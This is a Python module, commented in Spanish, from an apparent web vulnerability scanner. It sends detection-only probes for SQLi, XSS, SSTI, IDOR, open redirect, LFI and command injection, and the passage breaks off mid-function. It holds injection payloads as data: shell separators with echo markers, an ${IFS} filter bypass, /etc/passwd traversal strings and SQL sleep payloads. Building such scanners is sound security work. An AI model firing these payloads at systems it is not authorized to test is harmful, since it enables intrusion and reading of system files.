"""Sondas activas de detección (`--active-probes`).

Eje de intrusividad, independiente de `--deep` ("cuánto miro" vs "qué tan
intrusivo soy"): nunca se activa por defecto, ni siquiera bajo `--deep`.

SOLO detección, nunca explotación: un único payload no destructivo por
técnica, comparado contra una petición base sin payload para reducir
falsos positivos. Ningún hallazgo de este módulo se marca como
"explotado" — el texto de cada `Finding` deja la verificación/explotación
como tarea manual del usuario, tal como se pidió explícitamente.

Objetivos: `host.endpoints` (de `endpoint_discovery`) o, en modo manual,
un único `Endpoint` construido desde `--param "https://target.com/search?q="`.

Cada hallazgo lleva también `confidence` (ver `models.Confidence`), un eje
independiente de la severidad: cuánto nos fiamos de la señal, no cuánto
importaría si fuera real.

Técnicas, severidad y confianza acordadas:
  - SSTI    ({{7*7}} -> 49, confirmado con una segunda expresión,          CRITICAL / CERTAIN
            varios motores de plantillas — ver `_SSTI_STYLES`)
  - SQLi    (comilla simple + error de BD visible o 500 nuevo)             HIGH / FIRM
  - XSS     (marcador único reflejado sin escapar, varias variantes)       HIGH / FIRM
  - IDOR    (ID vecino con respuesta distinta y sin señal de error)        MEDIUM/HIGH, TENTATIVE/FIRM
            (HIGH+FIRM si la sesión venía de --cookie: ahí sí hay control de
            acceso real que comprobar, no solo una respuesta curiosa sin sesión)
  - Open redirect (canario externo en parámetros con forma de redirect,   MEDIUM/HIGH, CERTAIN
            sin seguir la redirección; HIGH si el parámetro es OAuth-like)
  - LFI/path traversal (firma de /etc/passwd o windows/win.ini ausente     HIGH / CERTAIN
            en la respuesta base)
  - Command injection (marcador único de un echo inyectado con varios      CRITICAL / CERTAIN
            separadores/operadores de shell — ver `_CMD_INJECTION_PAYLOADS`)
  - SSRF    (solo nombre/valor de parámetro con forma de URL, SIN payload  INFO/LOW, TENTATIVE
            activo salvo que el propio usuario use un receptor OOB a mano)

Primer filtro, pensado para iterar con uso real en labs (pentest-tools,
PortSwigger): heurísticas simples, no un motor de reglas completo.
"""
from __future__ import annotations

import argparse
import re
import sys
import time
import uuid
from urllib.parse import urlparse

from ..http_client import FetchResult, HttpClient
from ..models import Confidence, Endpoint, Evidence, Finding, HostResult, Severity
from . import oob_provider
from .endpoint_discovery import endpoint_from_url

MODULE_NAME = "active_probes"

# Topes duros: un sitio real puede tener cientos de endpoints/parámetros,
# y cada uno aquí cuesta varias peticiones (SQLi+XSS+SSTI+IDOR por parámetro).
MAX_ENDPOINTS = 40
MAX_PARAMS_PER_ENDPOINT = 6
PROBE_TIMEOUT = 12

_SQL_ERROR_PATTERNS = re.compile(
    r"sql syntax|mysql_fetch|you have an error in your sql|unclosed quotation mark|"
    r"quoted string not properly terminated|pg_query\(|sqlite3\.OperationalError|"
    r"ORA-\d{5}|odbc (?:driver|microsoft access)|warning: mysqli?|"
    r"syntax error at or near|sqlstate\[|System\.Data\.SqlClient",
    re.IGNORECASE,
)
_DENY_PATTERNS = re.compile(
    r"access denied|forbidden|not authorized|unauthoriz|no permission|"
    r"acceso denegado|no autorizado|no tienes permiso",
    re.IGNORECASE,
)
_ID_PARAM_NAME = re.compile(r"(^|_)id$", re.IGNORECASE)
_SSRF_PARAM_NAME = re.compile(
    r"url|uri|link|redirect|return|callback|webhook|src|target|dest|path|"
    r"load|fetch|proxy|next|continue|image|avatar|site|host",
    re.IGNORECASE,
)
_SSRF_VALUE_RE = re.compile(r"^(https?://|//|[\w.-]+\.[a-z]{2,}(/|$))", re.IGNORECASE)
# `?`, `=` y `&` no son especiales para bash/zsh dentro de comillas — no
# necesitan escaparse, y un "\?"/"\=" copiado de otro sitio suele colarse
# como backslash LITERAL en la URL, rompiéndola en silencio.
_SUSPICIOUS_SHELL_ESCAPE_RE = re.compile(r"\\[?=&]")


def argparse_param(raw: str) -> Endpoint:
    """`type=` para argparse: construye el Endpoint manual de `--param`.

    Tiene que ser una URL ABSOLUTA (con esquema y host). Una ruta relativa
    como '/filter?category=' parsea sin error pero luego ninguna petición
    puede salir con ella — y antes eso se traducía en un silencioso "sin
    hallazgos" sin pista de qué había fallado.
    """
    if _SUSPICIOUS_SHELL_ESCAPE_RE.search(raw):
        print(
            "\033[33m"  # amarillo, para que destaque sin depender de rich (este módulo no lo usa)
            f"[nexrecon] aviso: '{raw}' contiene '\\?', '\\=' o '\\&'. En bash/zsh, dentro "
            "de comillas esos caracteres NO necesitan escaparse — ese backslash puede "
            "colarse literal en la URL y romperla en silencio. Si el resultado no es el "
            "esperado, prueba sin backslashes: --param 'https://target.com/search?q='"
            "\033[0m",
            file=sys.stderr,
        )
    parsed = urlparse(raw)
    if parsed.scheme not in ("http", "https") or not parsed.netloc:
        raise argparse.ArgumentTypeError(
            f"'{raw}' no es una URL completa — falta el esquema y/o el host "
            "(usa 'https://target.com/search?q=', no solo '/search?q=' o 'search?q=')"
        )
    ep = endpoint_from_url(raw, source="manual")
    # Válido con un parámetro de query O un ID puro al final de la ruta
    # (`/orders/4`, estilo REST — ver `_path_id_segment`): antes solo lo
    # primero, así que `--param` rechazaba justo el caso de un IDOR en la
    # propia URL en vez de en un parámetro, encontrado probando un lab propio.
    if not ep.params and not (ep.method == "GET" and _path_id_segment(raw)):
        raise argparse.ArgumentTypeError(
            f"'{raw}' no tiene ningún parámetro de query ni un ID al final de la ruta "
            "(se esperaba algo como 'https://target.com/search?q=' o "
            "'https://target.com/orders/4')"
        )
    return ep


def _finding(title: str, severity: Severity, ep: Endpoint, param: str, detail: str,
            confidence: Confidence = Confidence.FIRM, evidence: Evidence | None = None) -> Finding:
    return Finding(
        title=title, severity=severity,
        detail=f"{ep.method} {ep.url} (parámetro: {param}, origen: {ep.source}). {detail}",
        module=MODULE_NAME, confidence=confidence, evidence=evidence,
    )


def _effective_body_type(ep: Endpoint) -> str:
    return "query" if ep.method == "GET" else ep.body_type


def _evidence(client: HttpClient, ep: Endpoint, params: dict[str, str],
              res: FetchResult, url: str | None = None) -> Evidence:
    """PoC reproducible: la petición exacta que disparó la señal + un
    fragmento de la respuesta. Nunca lleva el valor de la cookie, solo
    sus nombres (igual que el resto del reporte) — ver `Evidence.as_curl`.

    `url`: por defecto `ep.url`, pero el IDOR de ID en la ruta manda la
    petición de verdad a una URL vecina distinta (`/orders/5`, no
    `/orders/4`) — el curl de PoC debe reflejar la petición real, no la
    del `Endpoint` original.
    """
    snippet = res.text[:300].replace("\n", " ").strip() if res.text else ""
    return Evidence(
        method=ep.method, url=url or ep.url, params=params, body_type=_effective_body_type(ep),
        response_status=res.status_code, response_snippet=snippet,
        cookie_names=client.auth.names if client.auth else [],
    )


def _send(client: HttpClient, ep: Endpoint, params: dict[str, str]) -> FetchResult | None:
    """Respeta el método y el tipo de body del `Endpoint` por completo, no
    solo GET/POST: PUT/PATCH/DELETE con body van tal cual, y `body_type`
    decide si el body va como form (`data=`) o como JSON de verdad
    (`json_body=`) para APIs que lo esperan así (ver `Endpoint.body_type`,
    normalmente puesto por `api_discovery.discover_openapi`).
    """
    if ep.method == "GET":
        res = client.request("GET", ep.url, params=params, timeout=PROBE_TIMEOUT)
    elif ep.body_type == "json":
        res = client.request(ep.method, ep.url, json_body=params, timeout=PROBE_TIMEOUT)
    else:
        res = client.request(ep.method, ep.url, data=params, timeout=PROBE_TIMEOUT)
    return res if res.ok else None


# --------------------------------------------------------------- técnicas

def _probe_sqli(client: HttpClient, ep: Endpoint, name: str, value: str,
                baseline: FetchResult) -> list[Finding]:
    params = {**ep.params, name: value + "'"}
    res = _send(client, ep, params)
    if not res:
        return []
    new_error = _SQL_ERROR_PATTERNS.search(res.text) and not _SQL_ERROR_PATTERNS.search(baseline.text)
    new_500 = res.status_code == 500 and baseline.status_code != 500
    if not (new_error or new_500):
        return []
    return [_finding(
        f"Posible SQLi en parámetro '{name}'", Severity.HIGH, ep, name,
        "Añadir una comilla simple al valor original provocó un error de base de "
        "datos (o un 500) que no aparece con el valor sin modificar. Verificar "
        "manualmente, p. ej. con sqlmap; no se ha intentado extraer ni explotar nada.",
        evidence=_evidence(client, ep, params, res),
    )]


# SQLi ciego, booleano: sin error de BD visible, la condición VERDADERA debe
# dar una respuesta parecida a la original y la FALSA una claramente distinta
# — comparado por longitud, no por igualdad exacta (variables como timestamps
# o contadores de visitas harían fallar una comparación byte a byte).
_SQLI_BOOLEAN_PAIRS = (
    ("' AND '1'='1", "' AND '1'='2"),   # contexto string, comilla simple
    ('" AND "1"="1', '" AND "1"="2'),   # contexto string, comilla doble
    (" AND 1=1", " AND 1=2"),           # contexto numérico, sin comillas
)
_SQLI_LENGTH_TOLERANCE = 0.05  # 5% de diferencia de tamaño se considera "igual"

# SQLi ciego, basado en tiempo: payloads de sleep de los motores más
# comunes. Deliberadamente solo 2 (no uno por motor): cada intento añade
# ~SQLI_TIME_DELAY segundos si NO es vulnerable, y ya se prueba por
# parámetro — más payloads multiplica el coste de --active-probes en
# endpoints limpios. Amplía esta lista con uso real si hace falta más
# cobertura (p. ej. pg_sleep para Postgres, BENCHMARK() como alternativa).
SQLI_TIME_DELAY = 3
SQLI_TIME_THRESHOLD = 2.3  # margen bajo el delay para tolerar jitter de red
_SQLI_TIME_PAYLOADS = (
    f"' AND SLEEP({SQLI_TIME_DELAY})-- -",            # MySQL/MariaDB
    f"'; WAITFOR DELAY '0:0:{SQLI_TIME_DELAY}'--",    # MSSQL
)


def _similar_length(a: str, b: str, tolerance: float = _SQLI_LENGTH_TOLERANCE) -> bool:
    if not a and not b:
        return True
    longer = max(len(a), len(b)) or 1
    return abs(len(a) - len(b)) / longer <= tolerance


def _probe_sqli_boolean(client: HttpClient, ep: Endpoint, name: str, value: str,
                        baseline: FetchResult) -> list[Finding]:
    for true_suffix, false_suffix in _SQLI_BOOLEAN_PAIRS:
        true_params = {**ep.params, name: value + true_suffix}
        false_params = {**ep.params, name: value + false_suffix}
        res_true = _send(client, ep, true_params)
        res_false = _send(client, ep, false_params)
        if not res_true or not res_false:
            continue
        if res_true.status_code != baseline.status_code or res_false.status_code != baseline.status_code:
            continue  # un cambio de status real ya lo cubre la rama basada en error/500
        if _SQL_ERROR_PATTERNS.search(res_true.text) or _SQL_ERROR_PATTERNS.search(res_false.text):
            continue  # eso es la rama basada en error, no ciega
        if _similar_length(res_true.text, baseline.text) and not _similar_length(res_false.text, baseline.text):
            return [_finding(
                f"Posible SQLi ciego (boolean-based) en parámetro '{name}'", Severity.HIGH, ep, name,
                f"La condición verdadera ({true_suffix!r}) devuelve una respuesta de tamaño "
                f"similar a la original, pero la falsa ({false_suffix!r}) devuelve una "
                "claramente distinta, sin ningún error de BD visible en ninguna de las dos "
                "— compatible con SQLi ciego booleano. Verificar manualmente, p. ej. con "
                "sqlmap --technique=B; no se ha intentado extraer ni explotar nada.",
                confidence=Confidence.TENTATIVE,
                evidence=_evidence(client, ep, false_params, res_false),
            )]
    return []


def _probe_sqli_time(client: HttpClient, ep: Endpoint, name: str, value: str,
                     baseline: FetchResult) -> list[Finding]:
    for payload in _SQLI_TIME_PAYLOADS:
        params = {**ep.params, name: value + payload}
        start = time.monotonic()
        res = _send(client, ep, params)
        elapsed = res.elapsed if res else (time.monotonic() - start)
        if not res:
            continue
        if elapsed - baseline.elapsed >= SQLI_TIME_THRESHOLD:
            return [_finding(
                f"Posible SQLi ciego (time-based) en parámetro '{name}'", Severity.HIGH, ep, name,
                f"El payload {payload!r} tardó {elapsed:.1f}s frente a {baseline.elapsed:.1f}s "
                f"de la petición original (retraso esperado: {SQLI_TIME_DELAY}s) — compatible "
                "con SQLi ciego basado en tiempo. Repite la prueba para descartar que el "
                "retraso venga de latencia de red puntual; verificar manualmente con sqlmap "
                "--technique=T. No se ha intentado extraer ni explotar nada.",
                confidence=Confidence.TENTATIVE,
                evidence=_evidence(client, ep, params, res),
            )]
    return []


def _probe_xss(client: HttpClient, ep: Endpoint, name: str, value: str,
               _baseline: FetchResult) -> list[Finding]:
    """Varias variantes de marcador, no solo una: una app puede escapar
    comillas pero no ángulos (o al revés), y una sola variante compuesta
    se pierde esos casos aunque el parámetro sea igualmente vulnerable.
    Se prueba cada una por separado y basta con que UNA se refleje intacta.
    """
    tag = uuid.uuid4().hex[:10]
    variants = (
        f'<nxr{tag}a>',          # ruptura de contexto HTML (texto plano)
        f'"><nxr{tag}b>',        # ruptura de atributo con comillas dobles
        f"'><nxr{tag}c>",        # ruptura de atributo con comillas simples
    )
    for marker in variants:
        params = {**ep.params, name: value + marker}
        res = _send(client, ep, params)
        if res and marker in res.text:
            return [_finding(
                f"Posible XSS reflejado en parámetro '{name}'", Severity.HIGH, ep, name,
                f"El marcador único {marker!r} se reflejó TAL CUAL en la respuesta (sin "
                "codificar), sin que la página lo escape. Verificar manualmente si cae en "
                "un contexto ejecutable; no se ha intentado disparar ningún script.",
                evidence=_evidence(client, ep, params, res),
            )]
    return []


# Varios motores de plantillas, cada uno con su propia sintaxis — se
# prueban todos porque no hay forma de saber de antemano cuál usa el
# target. Cada estilo exige su propia doble confirmación (7*7->49 y
# 8*8->64) para no depender de una coincidencia.
# Jinja2/Twig primero porque es el más común y es el que ya venía
# funcionando — no se quita, solo se añaden más estilos detrás.
_SSTI_STYLES = (
    ("{{7*7}}", "{{8*8}}"),        # Jinja2 / Twig
    ("${7*7}", "${8*8}"),          # Freemarker
    ("<%= 7*7 %>", "<%= 8*8 %>"),  # ERB (Ruby/Rails)
    ("{7*7}", "{8*8}"),            # Smarty
)


def _probe_ssti(client: HttpClient, ep: Endpoint, name: str, value: str,
                baseline: FetchResult) -> list[Finding]:
    def hit(expr: str, product: str) -> tuple[bool, dict[str, str] | None, FetchResult | None]:
        params = {**ep.params, name: value + expr}
        res = _send(client, ep, params)
        ok = bool(
            res and expr not in res.text and product in res.text and product not in baseline.text
        )
        return ok, (params if ok else None), (res if ok else None)

    for expr_a, expr_b in _SSTI_STYLES:
        ok_a, _params_a, _res_a = hit(expr_a, "49")
        if not ok_a:
            continue
        ok_b, params_b, res_b = hit(expr_b, "64")
        if ok_b:
            return [_finding(
                f"Posible SSTI en parámetro '{name}'", Severity.CRITICAL, ep, name,
                f"{expr_a} se evaluó a 49 y {expr_b} a 64 en la respuesta (ambos ausentes "
                "con el valor original) — el motor de plantillas está ejecutando la "
                "entrada del usuario. Suele escalar a RCE casi de inmediato: verificar "
                "manualmente con cuidado, en un entorno autorizado; no se ha intentado "
                "ejecutar código. Nota: si el campo ya está dentro de una expresión de "
                "plantilla abierta por la propia app (p. ej. necesitas cerrarla con '}}' "
                "antes de la tuya), esta sonda no lo detecta — es un caso específico del "
                "lab/app, no genérico.",
                confidence=Confidence.CERTAIN,
                evidence=_evidence(client, ep, params_b, res_b),
            )]
    return []


def _path_id_segment(url: str) -> str | None:
    """Último segmento de la ruta, si es un ID numérico puro (`/orders/4`,
    `/users/17`) — igual que `_ID_PARAM_NAME` pero para IDOR estilo REST, con
    el ID en la URL en vez de en la query string. Confirmado como hueco real
    probando un lab propio: un `Endpoint` sin query (p. ej. descubierto por
    `endpoint_discovery` como página de segundo nivel, o fijado a mano con
    `--param`) con un ID en la ruta nunca se consideraba IDOR-able, porque
    tanto `_probe_idor` como `probe_dual_session` solo miraban `ep.params`.
    """
    path = urlparse(url).path.rstrip("/")
    last = path.rsplit("/", 1)[-1]
    return last if last.isdigit() else None


def _neighbor_path_url(url: str, new_id: str) -> str:
    parsed = urlparse(url)
    path = parsed.path.rstrip("/")
    prefix = path.rsplit("/", 1)[0]
    return parsed._replace(path=f"{prefix}/{new_id}").geturl()


def _probe_path_idor(client: HttpClient, ep: Endpoint, path_id: str, baseline: FetchResult,
                     authenticated: bool) -> list[Finding]:
    value = int(path_id)
    for neighbor in (value + 1, value - 1):
        if neighbor < 0:
            continue
        neighbor_url = _neighbor_path_url(ep.url, str(neighbor))
        res = client.request("GET", neighbor_url, timeout=PROBE_TIMEOUT)
        if (not res.ok or res.status_code != 200 or baseline.status_code != 200
                or res.text == baseline.text or _DENY_PATTERNS.search(res.text)):
            continue
        severity = Severity.HIGH if authenticated else Severity.MEDIUM
        confidence = Confidence.FIRM if authenticated else Confidence.TENTATIVE
        return [_finding(
            f"Posible IDOR en el ID de la ruta ('{path_id}' -> '{neighbor}')", severity, ep,
            "(id en la ruta)",
            f"Cambiar el último segmento de la URL de {path_id} a {neighbor} "
            f"({neighbor_url}) devolvió 200 con un cuerpo distinto al original y sin "
            "señales de error/acceso denegado — podría ser un registro de otro usuario. "
            "A diferencia de un ID en query string, este va directamente en la ruta "
            "(estilo REST: /recurso/<id>). Verificar manualmente el contenido devuelto; "
            "no se ha extraído ni guardado nada de esa respuesta."
            + (" Sesión autenticada (--cookie): si el objeto pertenece a otra cuenta, "
               "es un control de acceso roto confirmable de inmediato." if authenticated else
               " Sin sesión activa: confirma primero si el recurso debería requerir login."),
            confidence=confidence,
            evidence=_evidence(client, ep, {}, res, url=neighbor_url),
        )]
    return []


def _probe_idor(client: HttpClient, ep: Endpoint, baseline: FetchResult,
                authenticated: bool) -> list[Finding]:
    findings = []
    for name, value in ep.params.items():
        if name in ep.hidden or not value.isdigit() or not _ID_PARAM_NAME.search(name):
            continue
        neighbor = str(int(value) + 1)
        params = {**ep.params, name: neighbor}
        res = _send(client, ep, params)
        if (not res or res.status_code != 200 or baseline.status_code != 200
                or res.text == baseline.text or _DENY_PATTERNS.search(res.text)):
            continue
        severity = Severity.HIGH if authenticated else Severity.MEDIUM
        confidence = Confidence.FIRM if authenticated else Confidence.TENTATIVE
        findings.append(_finding(
            f"Posible IDOR en parámetro '{name}'", severity, ep, name,
            f"Cambiar {name}={value} por {name}={neighbor} devolvió 200 con un cuerpo "
            "distinto al original y sin señales de error/acceso denegado — podría ser "
            "un registro de otro usuario. Verificar manualmente el contenido devuelto; "
            "no se ha extraído ni guardado nada de esa respuesta."
            + (" Sesión autenticada (--cookie): si el objeto pertenece a otra cuenta, "
               "es un control de acceso roto confirmable de inmediato." if authenticated else
               " Sin sesión activa: confirma primero si el recurso debería requerir login."),
            confidence=confidence, evidence=_evidence(client, ep, params, res),
        ))
    return findings


def _probe_ssrf_candidates(ep: Endpoint) -> list[Finding]:
    """Solo detección estática por nombre/forma del parámetro — SIN enviar
    ningún payload activo, tal como se decidió (salvo que el usuario quiera
    usar un receptor OOB propio para confirmar manualmente).
    """
    findings = []
    for name, value in ep.params.items():
        # A diferencia de SQLi/XSS/SSTI/IDOR, esto no manda ninguna petición,
        # así que SÍ se revisan los campos hidden: el candidato SSRF típico
        # (p. ej. `stockApi` en los labs de PortSwigger) suele venir oculto.
        value_looks_url = bool(value) and bool(_SSRF_VALUE_RE.match(value))
        if not (value_looks_url or _SSRF_PARAM_NAME.search(name)):
            continue
        severity = Severity.LOW if value_looks_url else Severity.INFO
        findings.append(_finding(
            f"Parámetro candidato a SSRF: '{name}'", severity, ep, name,
            "El nombre y/o el valor del parámetro sugieren que el servidor podría "
            "hacer una petición a la URL indicada. No se ha enviado ningún payload "
            "activo (solo detección estática del candidato). Para confirmar, usa "
            "manualmente un receptor OOB propio (p. ej. requestrepo.com o interactsh) "
            "— esta herramienta no lo hace por ti.",
            confidence=Confidence.TENTATIVE,
        ))
    return findings


# ------------------------------------------------------- open redirect

_REDIRECT_PARAM = re.compile(
    r"(?i)^(?:url|uri|redirect|redirect_uri|return|returnurl|returnto|"
    r"goto|next|dest|destination|continue|r|u|target|callback)$"
)
# .invalid es el TLD reservado para esto (RFC 2606): nunca resuelve, nunca
# se visita de verdad — el canario es inerte incluso si algo lo siguiera.
_REDIRECT_CANARY = "nxr-redirect.invalid"
_OAUTH_LIKE_PARAMS = {"redirect_uri", "returnurl", "callback"}


def _send_no_redirect(client: HttpClient, ep: Endpoint, params: dict[str, str]) -> FetchResult | None:
    if ep.method == "GET":
        res = client.request("GET", ep.url, params=params, allow_redirects=False, timeout=PROBE_TIMEOUT)
    elif ep.body_type == "json":
        res = client.request(ep.method, ep.url, json_body=params, allow_redirects=False, timeout=PROBE_TIMEOUT)
    else:
        res = client.request(ep.method, ep.url, data=params, allow_redirects=False, timeout=PROBE_TIMEOUT)
    return res if res.ok else None


def _probe_open_redirect(client: HttpClient, ep: Endpoint, name: str, value: str,
                         _baseline: FetchResult) -> list[Finding]:
    if not _REDIRECT_PARAM.match(name):
        return []
    for payload in (f"https://{_REDIRECT_CANARY}/", f"//{_REDIRECT_CANARY}/"):
        params = {**ep.params, name: payload}
        res = _send_no_redirect(client, ep, params)
        if not res:
            continue
        location = {k.lower(): v for k, v in (res.headers or {}).items()}.get("location", "")
        if 300 <= res.status_code < 400 and _REDIRECT_CANARY in urlparse(location).netloc:
            severity = Severity.HIGH if name.lower() in _OAUTH_LIKE_PARAMS else Severity.MEDIUM
            return [_finding(
                f"Open redirect en parámetro '{name}'", severity, ep, name,
                f"Con el valor '{payload}', la respuesta ({res.status_code}) trae "
                f"Location: {location!r}, apuntando al canario externo. No se siguió la "
                "redirección; verificar manualmente el impacto (phishing, robo de token "
                "en flujos OAuth si el parámetro es de ese tipo).",
                confidence=Confidence.CERTAIN,
                evidence=_evidence(client, ep, params, res),
            )]
    return []


# --------------------------------------------------------- LFI / traversal

_LFI_PASSWD_RE = re.compile(r"root:.*?:0:0:", re.MULTILINE)
_LFI_WININI_RE = re.compile(r"\[extensions\]|for 16-bit app support", re.IGNORECASE)
_LFI_PAYLOADS = (
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",                 # bypass de filtro simple de "../"
    "%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",    # URL-encoded
    "../../../../../../windows/win.ini",
)
# Deliberadamente SIN payloads de null-byte (%00): técnica obsoleta en
# intérpretes modernos y solo añade ruido.


def _probe_lfi(client: HttpClient, ep: Endpoint, name: str, value: str,
               baseline: FetchResult) -> list[Finding]:
    for payload in _LFI_PAYLOADS:
        params = {**ep.params, name: payload}
        res = _send(client, ep, params)
        if not res:
            continue
        got_passwd = bool(_LFI_PASSWD_RE.search(res.text)) and not _LFI_PASSWD_RE.search(baseline.text)
        got_wini = bool(_LFI_WININI_RE.search(res.text)) and not _LFI_WININI_RE.search(baseline.text)
        if got_passwd or got_wini:
            target = "/etc/passwd" if got_passwd else "windows/win.ini"
            return [_finding(
                f"Posible LFI/Path Traversal en parámetro '{name}'", Severity.HIGH, ep, name,
                f"El payload '{payload}' devolvió contenido de {target} ausente en la "
                "respuesta base. Verificar manualmente; no se ha extraído ningún fichero "
                "más allá de confirmar la firma en la respuesta.",
                confidence=Confidence.CERTAIN,
                evidence=_evidence(client, ep, params, res),
            )]
    return []


# --------------------------------------------------- command injection

# Marcador único (como XSS/open redirect), no una firma de salida fija
# (whoami, id...) — cero ambigüedad y nada que un backend "normal" pueda
# producir por casualidad. Payloads construidos SOLO con caracteres
# literales de shell, nunca con secuencias %XX ya codificadas: `requests`
# codifica el valor del parámetro una vez, así que un "%0a" en el payload
# llegaría como "%250a" en la petición real y el backend lo vería como
# texto literal "%0a", no como un salto de línea — el mismo motivo por el
# que el bypass "URL-encoded" de `_LFI_PAYLOADS` tampoco llega a decodificar
# nunca del todo (hueco conocido de ese módulo, no se toca aquí).
_CMD_INJECTION_PAYLOADS = (
    "; echo {marker}",        # separador clásico de comandos (sh/bash)
    "| echo {marker}",        # pipe
    "`echo {marker}`",        # backticks — sigue funcionando si ';'/'|' están filtrados
    "$(echo {marker})",       # command substitution, mismo motivo que las backticks
    ";echo${{IFS}}{marker}",  # bypass de filtro de ESPACIO: ${IFS} hace de espacio en sh/bash
)


def _probe_command_injection(client: HttpClient, ep: Endpoint, name: str, value: str,
                             baseline: FetchResult) -> list[Finding]:
    marker = f"nxrcmd{uuid.uuid4().hex[:10]}"
    for template in _CMD_INJECTION_PAYLOADS:
        suffix = template.format(marker=marker)
        params = {**ep.params, name: value + suffix}
        res = _send(client, ep, params)
        if res and marker in res.text and marker not in baseline.text:
            return [_finding(
                f"Posible inyección de comandos del sistema en parámetro '{name}'",
                Severity.CRITICAL, ep, name,
                f"El payload {suffix!r} hizo que el marcador único {marker!r} apareciera en "
                "la respuesta (ausente en la petición base) — el servidor ejecuta parte de "
                "la entrada como comando del sistema. Verificar manualmente con cuidado, en "
                "un entorno autorizado; no se ha intentado ejecutar nada más allá de un echo "
                "inocuo.",
                confidence=Confidence.CERTAIN,
                evidence=_evidence(client, ep, params, res),
            )]
    return []


# ----------------------------------------------------------------- runner

def probe_endpoint(client: HttpClient, ep: Endpoint, authenticated: bool) -> list[Finding]:
    testable = [(n, v) for n, v in ep.params.items() if n not in ep.hidden]
    # IDOR estilo REST (`/orders/4`, ver `_path_id_segment`): solo tiene
    # sentido en GET — un método con body no suele tener un "ID vecino" en
    # la propia ruta de la misma forma.
    path_id = _path_id_segment(ep.url) if ep.method == "GET" else None
    findings = _probe_ssrf_candidates(ep)  # no necesita baseline ni red
    if not testable and not path_id:
        return findings

    baseline = _send(client, ep, ep.params)
    if baseline is None:
        # Antes esto se traducía en un "sin hallazgos" indistinguible de
        # "se probó y no había nada" — aquí ni siquiera se pudo probar.
        findings.append(_finding(
            "No se pudo probar este endpoint", Severity.INFO, ep,
            ", ".join(n for n, _ in testable) or "(id en la ruta)",
            "La petición de referencia (sin payload) falló — revisa que la URL "
            "incluya esquema y host, que sea alcanzable, y que el método/parámetros "
            "sean correctos. No se puede descartar una vulnerabilidad sin haber "
            "podido probarla.",
        ))
        return findings

    for name, value in testable[:MAX_PARAMS_PER_ENDPOINT]:
        # Boolean/time-based solo se prueban si la rama basada en error no
        # encontró nada: son más lentas (hasta varias peticiones de ~3s cada
        # una) y redundantes si el parámetro ya salió vulnerable por error.
        sqli_findings = _probe_sqli(client, ep, name, value, baseline)
        if not sqli_findings:
            sqli_findings = _probe_sqli_boolean(client, ep, name, value, baseline)
        if not sqli_findings:
            sqli_findings = _probe_sqli_time(client, ep, name, value, baseline)
        findings += sqli_findings
        findings += _probe_xss(client, ep, name, value, baseline)
        findings += _probe_ssti(client, ep, name, value, baseline)
        findings += _probe_open_redirect(client, ep, name, value, baseline)
        findings += _probe_lfi(client, ep, name, value, baseline)
        findings += _probe_command_injection(client, ep, name, value, baseline)
    if testable:
        findings += _probe_idor(client, ep, baseline, authenticated)
    if path_id:
        findings += _probe_path_idor(client, ep, path_id, baseline, authenticated)
    return findings


def run(client: HttpClient, host: HostResult, manual: Endpoint | None = None) -> list[Finding]:
    """Punto de entrada. Sin `manual`, prueba `host.endpoints` con al menos
    un parámetro O con un ID en la propia ruta (hasta `MAX_ENDPOINTS`); con
    `manual` (de `--param`), es el ÚNICO objetivo — así se apunta a un campo
    concreto (o a una URL con ID en la ruta, ver `argparse_param`).
    """
    targets = [manual] if manual else [
        e for e in host.endpoints
        if e.params or (e.method == "GET" and _path_id_segment(e.url))
    ][:MAX_ENDPOINTS]

    authenticated = client.auth is not None
    findings: list[Finding] = []
    for ep in targets:
        findings += probe_endpoint(client, ep, authenticated)
    return findings


# --------------------------------------------- IDOR de doble sesión (--cookie2)

def probe_dual_session(client_a: HttpClient, client_b: HttpClient,
                       host: HostResult, manual: Endpoint | None = None) -> list[Finding]:
    """La prueba estándar de control de acceso roto: repetir la MISMA
    petición (mismo ID, sin adivinar un vecino) con una segunda sesión
    autenticada real. Si B ve lo mismo que A, está confirmado — no es una
    suposición basada en "la respuesta cambió al tocar el ID vecino"
    (`_probe_idor`), es dos identidades reales comparadas directamente.

    `manual` (de `--param`): bug real encontrado probando el lab del
    usuario — sin esto, `--param ".../orders/4" --cookie2 ...` no hacía
    NADA, porque esta función solo miraba `host.endpoints`, nunca el
    endpoint manual (afecta igual a un `--param` con query string, no
    solo al de ID en la ruta de esta misma ronda). Mismo patrón que `run()`.
    """
    def compare(res_a: FetchResult | None, res_b: FetchResult | None) -> tuple[Confidence, str] | None:
        if not res_a or res_a.status_code != 200:
            return None
        if not res_b or res_b.status_code != 200 or _DENY_PATTERNS.search(res_b.text):
            return None
        if res_a.text == res_b.text:
            return Confidence.CERTAIN, "IDÉNTICO"
        if _similar_length(res_a.text, res_b.text, tolerance=0.02):
            return Confidence.FIRM, "prácticamente idéntico"
        return None

    findings: list[Finding] = []
    targets = [manual] if manual else [
        e for e in host.endpoints
        if e.params or (e.method == "GET" and _path_id_segment(e.url))
    ][:MAX_ENDPOINTS]
    for ep in targets:
        for name, value in ep.params.items():
            if name in ep.hidden or not value.isdigit() or not _ID_PARAM_NAME.search(name):
                continue
            res_a = _send(client_a, ep, ep.params)
            res_b = _send(client_b, ep, ep.params)
            result = compare(res_a, res_b)
            if result is None:
                continue
            confidence, match_note = result
            findings.append(_finding(
                f"IDOR confirmado (doble sesión) en parámetro '{name}'", Severity.HIGH, ep, name,
                f"La sesión B (--cookie2) obtuvo un contenido {match_note} al de la sesión A "
                f"(--cookie) para {name}={value}, sin señal de error/acceso denegado — control "
                "de acceso roto confirmado con dos identidades reales, no una suposición de ID "
                "vecino. Verificar manualmente el contenido devuelto; no se ha extraído ni "
                "guardado nada.",
                confidence=confidence,
                evidence=_evidence(client_b, ep, ep.params, res_b),
            ))

        path_id = _path_id_segment(ep.url) if ep.method == "GET" else None
        if path_id is None:
            continue
        res_a = client_a.request("GET", ep.url, timeout=PROBE_TIMEOUT)
        res_b = client_b.request("GET", ep.url, timeout=PROBE_TIMEOUT)
        result = compare(res_a, res_b)
        if result is None:
            continue
        confidence, match_note = result
        findings.append(_finding(
            "IDOR confirmado (doble sesión) en el ID de la ruta", Severity.HIGH, ep,
            "(id en la ruta)",
            f"La sesión B (--cookie2) obtuvo un contenido {match_note} al de la sesión A "
            f"(--cookie) pidiendo la MISMA URL ({ep.url}, id={path_id} en la propia ruta), "
            "sin señal de error/acceso denegado — control de acceso roto confirmado con dos "
            "identidades reales. Verificar manualmente el contenido devuelto; no se ha "
            "extraído ni guardado nada.",
